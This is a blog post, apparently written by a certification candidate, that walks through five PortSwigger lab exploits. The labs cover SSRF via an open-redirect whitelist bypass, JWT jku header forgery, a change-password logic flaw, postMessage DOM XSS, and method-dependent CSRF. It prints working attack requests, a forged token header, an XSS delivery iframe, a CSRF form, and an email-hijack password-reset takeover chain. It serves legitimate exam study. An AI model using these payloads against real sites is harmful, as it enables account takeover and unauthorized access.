---
layout: post
title: "Coming In Cold: The First Run on the Real Mystery Lab"
date: 2026-11-29
categories: [web-security, walkthrough]
tags: [portswigger, bscp, mystery-lab, burp-suite, ssrf, open-redirect, jwt, csrf, dom-xss, access-control, identification]
excerpt: "First session on PortSwigger's real Mystery Lab instead of my own filtered pool — five labs, all stages mixed, objective hidden. Every time I guessed wrong on the first pass it wasn't the exploit I'd missed, it was which stage I was even in: a login that rejected the usual credentials had me hunting an auth bug while the real one was an SSRF three stages down."
lang: en
page_id: first-real-mystery-lab
permalink: /posts/first-real-mystery-lab/
---

`wiener:peter` bounced. So did every other obvious pair. A login that rejects the credentials you'd normally be handed is, nine times out of ten, the lab telling you *this is the bug* — go find the broken authentication. I spent the first two minutes of my first real Mystery Lab convinced I was in Stage 1, reading the error text for a username-enumeration tell. The actual bug was an SSRF, reachable only through an open redirect I hadn't even looked at yet. The login wasn't the target. It wasn't even a decoy for a *technique* — it was a decoy for the whole *stage*. That gap, between the stage I assumed and the stage I was actually in, is this entire post.

For three tests I rolled my own [Mystery Pool]({% post_url 2026-10-04-mystery-pool %}) with the step filtered on — [step one]({% post_url 2026-11-25-ten-rolls-step-one %}), [step two]({% post_url 2026-11-27-ten-rolls-step-two %}), [step three]({% post_url 2026-11-27-ten-rolls-step-three %}) — so I always knew whether I was hunting a foothold, an escalation, or an exfil. That filter was training wheels, and I [said at the end of the trilogy]({% post_url 2026-11-27-ten-rolls-step-three %}) what came next: **PortSwigger's actual Mystery Lab, objective hidden, random across every stage, nothing telling me what I'm looking at.** This is the first session on it. Five rolls, cold.

## The rules of the test

No step filter, no topic hint, objective hidden on load — the hardest version of the challenge. Five rolls, each solved from whatever was in front of me. Tools: Burp Scanner (targeted on single insertion points, never a crawl), Repeater, Intruder, the **JWT Editor** and **DOM Invader**, the exploit server, and my [BSCP cheatsheet](https://github.com/matteo-brandolino/bscp-exam-notes). Two of the five I let a tool identify — a targeted scan named the JWT bug, DOM Invader named the XSS sink — and I'll flag both honestly below, because "the tool found it" and "I'd have found it" are not the same sentence under exam pressure.

The thing I was actually measuring this time wasn't whether I could solve them — the trilogy already answered that. It was **how fast I could name what I was looking at with nobody telling me the category.** That turned out to be a two-part question, and the hard part wasn't the one I expected.

## Scoreboard

| # | Lab | Stage | Interactive? | The cold read |
|---|---|---|---|---|
| 1 | SSRF with filter bypass via open redirect | 3 | No | Login rejected creds → I guessed Stage 1 auth; the real bug was three stages down |
| 2 | JWT auth bypass via `jku` header injection | 2 | No | Creds worked → JWT in session → targeted scan, Certain |
| 3 | Change-password broken logic | 2 | No | Looked like brute-force-via-password-change; the behaviour said otherwise |
| 4 | DOM XSS via web message (`load-channel` → `iframe.src`) | 1 | Yes | DOM Invader flagged the sink before I'd typed a payload |
| 5 | CSRF — token validation depends on request method | 2 | Yes | change-email + token → one GET and the check vanished |

## The session

### Roll 1 — The login that lied about the stage (SSRF via open redirect filter bypass)

There was a login, and the usual credentials didn't work. Every reflex I'd built over three tests of step one said the same thing: *the login is the bug, you're in Stage 1, go find the authentication flaw* — enumeration via different error text, broken brute-force protection, something in the forgot-password flow. I read the error messages. I looked for a timing difference. I found nothing, because there was nothing to find there.

What actually mattered was a link I'd walked straight past: a "next product" navigation endpoint carrying a `path` parameter.

```http
GET /product/nextProduct?currentProductId=1&path=/product?productId=2 HTTP/2
Host: TARGET.web-security-academy.net
```

A parameter whose entire job is to hold a URL the server will redirect you to is the smell of an **open redirect**. The benign test first — point `path` at an external domain and watch what comes back:

```http
GET /product/nextProduct?path=https://example.com HTTP/2
```
```http
HTTP/2 302 Found
Location: example.com
```

A clean `302` with my value reflected straight into `Location`, no validation at all. Confirmed. And here's the discipline that pulled me out of the Stage 1 hole: **an open redirect is almost never the lab on its own.** On the severity scale it's close to the bottom — your browser gets a redirect, nobody's hurt. So it's never the destination; it's a *component*. The only question worth asking is what it connects to.

What it connected to was a stock-check endpoint that fetched a URL **server-side** — `stockApi`, the canonical SSRF shape. Point it directly at anything interesting and it refused: the parameter had a whitelist, same-origin URLs only. A direct internal address was silently rejected. That refusal is the tell — not "no bug," but "filtered" — and it's exactly the seam the open redirect fills. Feed `stockApi` a **same-origin** URL (passes the whitelist) that happens to be the open redirect, pointed at the internal target, and the server's own HTTP client follows the `302` somewhere the whitelist would never have allowed directly:

```http
POST /product/stock HTTP/2
Host: TARGET.web-security-academy.net

stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

The whitelist sees a `/product/...` path on its own origin and is happy; the server fetches it, hits the redirect, and lands on the internal admin panel. carlos deleted. **Stage 3, non-interactive** — the whole chain is the attacker's own requests, no victim anywhere.

One note worth keeping, because it quietly removed the lab's only rabbit hole: the textbook version of this chain keeps `currentProductId=1&path=...`, which drags an inner `&` into the `stockApi` value — and that `&` has to be encoded as `%26` or `path` detaches and becomes a parameter of the outer request instead. I dropped `currentProductId` entirely. With a single parameter there's no inner `&` to escape, and the whole encoding trap disappears. The lesson of the roll, though, isn't the payload — it's that I lost two minutes to the login because I let the first thing I saw decide the stage.

### Roll 2 — Let the scanner name it (JWT `jku` header injection)

This time the credentials worked. Logged straight in — so the login is just the door, and the bug is behind it: Stage 2 or Stage 3. The session cookie was a **JWT**, three base64 chunks, and that narrows the field fast. A JWT in the session is a step-two staple, and the only real question is *which* of the JWT family it is.

The fast move, botesjuan-style: a **targeted Scanner run on the single cookie insertion point** — not a crawl. It came back almost immediately:

> **JWT arbitrary `jku` header supported** — Severity High, Confidence **Certain**.

The advisory read it out plainly: the server trusts the token's `jku` header, fetches a public key from whatever URL that header names, and verifies the signature against *that key* — and Collaborator confirmed it had actually made the outbound fetch. If the server will verify a signature against a key you hand it, the signature stops proving anything at all. This is **JWT authentication bypass via `jku` header injection**, Stage 2, non-interactive.

The chain with **JWT Editor**:

1. Generate a fresh RSA key the server has never seen.
2. Export its public half as a **JWK Set** and host it on the exploit server:

```json
{ "keys": [ { "kty": "RSA", "e": "AQAB", "kid": "6b8408c0-1b4c-4e07-9d3d-f018c7c88c8a", "n": "pYMyVjgd...RDw" } ] }
```

3. In the token, set the `jku` header to that exploit-server URL, keep the `kid` identical to the JWK's, and change the payload's `sub` to `administrator`:

```json
{ "kid": "6b8408c0-1b4c-4e07-9d3d-f018c7c88c8a", "alg": "RS256", "jku": "https://EXPLOIT-SERVER.exploit-server.net/jwks.json" }
```

4. Sign with the matching private key, send as the `session` cookie.

`GET /admin` came back `200`, the user list rendered with its `Delete` buttons, and the server had nothing to check my embedded key against except the key itself. Copied the forged cookie, deleted carlos. Two traps worth naming: the **`kid` has to match** between the token header and the hosted JWK, and the **`jku` has to point at a URL the server can actually GET** (the exploit server, not Collaborator — Collaborator proves the fetch happens, it doesn't serve a key). Honest note: the scanner identified this one. That's fine for speed, but the manual tell — a JWT header carrying `jku`/`jwk`/`kid` is a key *you* get to influence — is the thing to keep sharp for the day the scanner says only "Tentative."

### Roll 3 — Don't force the first label (change-password broken logic)

A change-password form. The request handed me the whole shape at once:

```http
POST /my-account/change-password HTTP/2

csrf=...&username=wiener&current-password=peter&new-password-1=test&new-password-2=test1
```

Two things jumped out and pointed, confidently, at the wrong lab. There's a **`username`** parameter — so I can target another account — and I'd already set the two new-password fields to *different* values. Both of those are the exact setup for *Password brute-force via password change*: target `username=carlos`, keep the new passwords mismatched so you never actually change anything, and read the response as an oracle — "current password incorrect" vs "new passwords do not match" tells you when you've guessed carlos's password. I had the Intruder tab half-open.

Then I tried something cheaper before committing: I **removed the `current-password` field entirely** — not blanked it, left it out — and the request still went through. That one observation killed the brute-force theory. You don't need an oracle for a password you never have to prove you know. This isn't the brute-force lab at all; it's **broken logic** — a verification step that only runs when its input is present isn't a check, it's a suggestion. And paired with the `username` parameter, it's a direct takeover with no guessing:

```http
POST /my-account/change-password HTTP/2

csrf=...&username=administrator&new-password-1=test&new-password-2=test
```

No `current-password`, new passwords matching this time, `username=administrator`. The server rewrote the admin's password to one I chose, with no proof I'd ever known the old one. The honest check — a `200` is not a password change — was to log out and log back in as `administrator:test`. It worked. Admin panel, carlos deleted. **Stage 2, non-interactive.**

The lesson here is the one the trilogy kept teaching in different clothes: I nearly forced this into a lab it resembled. Two surface features (`username`, mismatched passwords) screamed brute-force, and the brute-force lab is real and uses this exact form — but the *behaviour*, a removable check, said something else. Identification isn't just naming the first thing that fits. It's refusing to commit until the behaviour agrees with the label. The [step-two run]({% post_url 2026-11-27-ten-rolls-step-two %}) had this exact trap with a change-password form too, and it cost time there; this time the cheap test came first.

### Roll 4 — The tool found the sink before I typed anything (DOM XSS via web message)

I had DOM Invader running, and before I'd built a single payload it had already done the identification for me:

> **Sink: `iframe.src`** · **Event: `message`** · frame `top`

That one line is the whole diagnosis. `Event: message` means the source isn't a URL parameter — it's a **`postMessage` listener**, a cross-window channel. The sink is an iframe's `src`. This is **DOM-based XSS via web messages**, Stage 1. To pick the payload I still had to read the listener source, and the source is where the exact exploit lives:

```javascript
window.addEventListener('message', function(e) {
    var iframe = document.createElement('iframe'), ACMEplayer = {element: iframe}, d;
    document.body.appendChild(iframe);
    try { d = JSON.parse(e.data); } catch(e) { return; }
    switch(d.type) {
        case "load-channel":
            ACMEplayer.element.src = d.url;   // the sink, zero sanitisation
            break;
        // ...
    }
}, false);
```

There's no content filter — the only gate is `JSON.parse` (the data must be valid JSON or the `catch` swallows it) and a `d.type` of `"load-channel"`. The `d.url` goes straight into `iframe.src`, which means a **`javascript:` URL** executes. No `indexOf('http')` trick needed, because there's no `indexOf` check to satisfy. Delivery is from the exploit server, because the attack needs a page that sends the message:

```html
<iframe src="https://TARGET.web-security-academy.net/"
  onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}","*")'></iframe>
```

The genuine rabbit hole here isn't the payload, it's the **escaping**. That JSON lives inside an HTML attribute, so every quote has to be `\"` — miss one and `JSON.parse` fails silently, the `catch` returns, and you're staring at a page that does nothing while the exploit is technically perfect. `print()` fired in the victim's browser, lab solved. **Stage 1, interactive**, exploit-server delivery. I'd seen this `load-channel` shape before — it was [a roll in step one]({% post_url 2026-11-25-ten-rolls-step-one %}) — but this time I met it cold, identified only by DOM Invader's source/sink panel, which is the honest way to measure whether the recognition has actually set in.

### Roll 5 — One GET and the check was gone (CSRF, method-dependent validation)

A change-email feature, and the request carried a CSRF token:

```http
POST /my-account/change-email HTTP/2

email=test@gmail.com&csrf=l4iUx83LQMRdzZgKC1TDto5A7U3diGL0
```

A change-email endpoint with a CSRF token is the canonical CSRF target, but "CSRF on change-email" is a hat covering a dozen different labs, and you tell them apart by *testing the token*, not looking at it. The cheapest test first: **change the method from POST to GET** and drop the token.

```http
GET /my-account/change-email?email=test2@gmail.com HTTP/2
```

The email changed. No token, wrong method, accepted anyway. This is **CSRF where token validation depends on the request method** — the server checks the token on `POST` and simply doesn't on `GET`. Stage 2, interactive. Because it's a GET, the delivery is a plain auto-submitting form (a top-level navigation sends the session cookie even under `SameSite=Lax`, which an `<img>` subresource wouldn't):

```html
<form action="https://TARGET.web-security-academy.net/my-account/change-email" method="GET">
  <input type="hidden" name="email" value="pwned@evil-user.net">
</form>
<script>document.forms[0].submit();</script>
```

A form with no `method` attribute defaults to GET — which is exactly the method that skips the check — so Burp's generated CSRF PoC works as-is once you confirm it's not forcing POST. Deliver to the victim, their browser makes the GET with their session, the email changes. **Stage 2, interactive**, exploit-server delivery.

This roll is the one worth dwelling on for the exam, because solving the Mystery Lab here only asked me to change *the victim's* email — but in the exam that's not escalation on its own, it's one link in a chain. The next section is that chain.

## The pattern

Three filtered tests had quietly trained one reflex I only noticed once the filter came off: **I was identifying the technique and assuming the stage.** With the Mystery Pool telling me "this is step one," all I ever had to name was *which* foothold. On the real thing, the first and most expensive mistake was never the exploit — it was the **stage**. Roll 1's login screamed Stage 1 authentication and the bug was a Stage 3 SSRF. Roll 3's form resembled a Stage 2 brute-force and the bug was a different Stage 2 entirely. Both times the thing in front of me was a decoy not for a payload but for a *category*, and I burned minutes solving the wrong kind of problem before the evidence corrected me.

So the cold-start question is really two questions, in order: **which stage am I in, and only then which technique.** And the discipline that answers the first one isn't cleverness, it's refusing to let the most prominent feature on the page pick the stage for you. A login is not automatically Stage 1. A change-password form is not automatically the brute-force lab. The stage is decided by *behaviour under a cheap test* — the open redirect that confirmed on the first probe, the `current-password` field that turned out to be removable, the token that evaporated on a GET — not by the first thing that catches your eye.

The second thread is smaller but saved Roll 1: **a low-severity finding is a chain link, not a verdict.** An open redirect on its own is nearly worthless, which is exactly why it's never the lab — it's the piece that makes a *different* bug reachable. Read every weak finding as "what does this connect to," never as "is this the bug." And the third, from rolls 2 and 4: **let the tool do the identification, then read the source to weaponise.** A targeted scanner named the `jku` trust; DOM Invader named the `iframe.src` sink. Neither handed me the exploit — the JWK hosting, the `load-channel` JSON, the escaping — and the gap between "named" and "exploited" is the part that doesn't survive if you only ever let the tool drive.

## Exam and field

**The CSRF escalation chain (Roll 5, finished properly).** In the exam, Stage 2 means reaching `/admin` as the administrator, and changing a victim's email isn't that — it's the first move of a chain. The full version:

1. **Recon** the administrator's username (Stage 1 work — comments, a leak, a profile page).
2. **Point the CSRF at an address you control.** The exploit server has an email client: anything sent to `*@YOUR-ID.exploit-server.net` lands in its log. So the delivered CSRF sets the *admin's* email — because the request runs in the admin's browser with the admin's session — to `takeover@YOUR-ID.exploit-server.net`.
3. **Trigger a password reset** for the admin's account. The reset link is mailed to the account's current email — now yours.
4. **Read the reset link** in the exploit server's email client, follow it, set a password you choose.
5. **Log in as administrator.** Stage 2 done.

The single idea: **CSRF doesn't log you in as the admin — it hijacks the admin's inbox, and the password reset turns that hijack into a takeover.** The CSRF is interactive (the admin has to load your page), but the reset you do yourself, so you're not waiting on a victim for the hard part.

**The identification tells, fastest first.** A login that rejects standard credentials is *a* candidate for Stage 1 auth, not a confirmation — confirm the stage with a cheap test before you commit, because the real bug may be elsewhere entirely. A parameter that holds a URL the *server* fetches is SSRF; if a direct internal target is silently refused, suspect a whitelist and look for an on-site open redirect to chain through it. A JWT in the session is a targeted-scan-in-one-click job — the `jku`/`jwk`/`kid` headers are keys you get to influence. A change-password or change-email request is worth probing by **deletion and by method** before anything else: a removable `current-password` is broken logic, a token that only matters on POST is method-dependent validation. And `Event: message` in DOM Invader means the source is a `postMessage` listener — read the handler, not the URL.

**Interactive vs not.** Three of these five were non-interactive (SSRF, JWT, broken-logic password change) — the profile you want under the clock, because nothing waits on a simulated victim. The two XSS/CSRF rolls needed the victim to load a page, which is fine but slower; know which kind you're holding before you budget the time.

## What comes next

This was the first cold run, and it did the job the trilogy couldn't: it showed me that my weak spot isn't exploitation, it's **stage identification under no information** — the two minutes I lost to a login, the half-open Intruder tab for the wrong lab. So the plan is just more of this: the real Mystery Lab, objective hidden, over and over, until naming the stage is as automatic as naming the technique already is. The metric I'm watching now isn't "did I solve it" — it's "how long until I stopped looking in the wrong stage." When that number is near zero, I book the exam.

## Takeaways

- With nothing telling you the stage, your first wrong guess is usually the *stage*, not the exploit — a login that rejects the usual credentials is a candidate for Stage 1 auth, not proof of it.
- A low-severity finding like an open redirect is a chain link, never the lab — read every weak bug as "what does this connect to," and an open redirect plus a URL-fetching parameter is an SSRF whitelist bypass.
- Don't force the first label: a `username` field and mismatched passwords look like brute-force-via-password-change, but a *removable* `current-password` is broken logic — let behaviour under a cheap test pick the lab, not resemblance.
- Let the tool identify, then read the source to weaponise — a targeted scan naming `jku`, or DOM Invader naming an `iframe.src` sink, is the start; the JWK hosting and the escaping are still on you.
- CSRF on change-email is escalation only as a chain: hijack the admin's email to an exploit-server address, trigger a password reset, read the link, take the account.

## Useful references

- [PortSwigger Web Security Academy: SSRF](https://portswigger.net/web-security/ssrf) · [JWT attacks](https://portswigger.net/web-security/jwt) · [Authentication](https://portswigger.net/web-security/authentication) · [DOM-based XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based) · [CSRF](https://portswigger.net/web-security/csrf)
- [PortSwigger: SSRF with filter bypass via open redirection](https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection) · [JWT authentication bypass via jku header injection](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jku-header-injection) · [CSRF where token validation depends on request method](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method)
- [Mystery Pool — the filtered tool I trained on first]({% post_url 2026-10-04-mystery-pool %}) · [Ten rolls into step one]({% post_url 2026-11-25-ten-rolls-step-one %}) · [step two]({% post_url 2026-11-27-ten-rolls-step-two %}) · [step three]({% post_url 2026-11-27-ten-rolls-step-three %})
- [When a CSRF token is tied to a non-session cookie]({% post_url 2026-11-16-csrf-token-tied-to-non-session-cookie %}) · [Five rolls into step two]({% post_url 2026-11-17-five-rolls-into-step-two %})
- [botesjuan — Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study) · [My BSCP exam notes](https://github.com/matteo-brandolino/bscp-exam-notes)

*All techniques shown were performed on an isolated lab environment (PortSwigger's Web Security Academy). Running these attacks against systems you don't own or have written authorization to test is illegal in most jurisdictions.*
